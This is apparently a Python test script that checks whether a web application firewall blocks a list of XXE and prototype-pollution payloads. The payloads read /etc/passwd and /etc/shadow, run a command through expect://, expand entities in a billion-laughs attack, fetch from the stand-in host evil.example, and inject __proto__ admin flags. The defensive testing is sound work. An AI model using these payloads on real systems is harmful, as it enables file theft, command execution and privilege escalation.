from waf import WAFGuard
w = WAFGuard()
cases = [
 ("xxe doctype",
  '<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'),
 ("xxe param",
  '<!DOCTYPE r [<!ENTITY % p SYSTEM "http://evil.example/x"> %p;]>'),
 ("xxe php filter",
  '<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=index">'),
 ("xxe expect",
  '<!ENTITY x SYSTEM "expect://id">'),
 ("xxe billion laughs",
  '<!ENTITY a "xxxxxxxxxx"><!ENTITY b "&a;&a;&a;&a;&a;">'),
 ("xxe svg",
  '<svg><!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]></svg>'),
 ("xxe xinclude",
  '<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></r>'),
 ("xxe utf16 entity",
  '<!ENTITY x SYSTEM "file:///etc/shadow">'),
 ("proto json",
  '{"__proto__":{"admin":true}}'),
 ("proto nested",
  '{"a":{"__proto__":{"polluted":1}}}'),
 ("proto constructor",
  '{"constructor":{"prototype":{"admin":true}}}'),
 ("proto bracket",
  '__proto__[admin]=true'),
 ("proto dot",
  '__proto__.admin=true'),
 ("proto urlencoded",
  'a[__proto__][polluted]=yes'),
 ("proto constructor bracket",
  'constructor[prototype][admin]=true'),
 ("proto array",
  '{"__proto__":[{"polluted":1}]}'),
]
for name, payload in cases:
    r = w.check(payload)
    print(name,
          "BLOCKED" if r["blocked"]
          else "ALLOWED",
          r.get("category", ""))
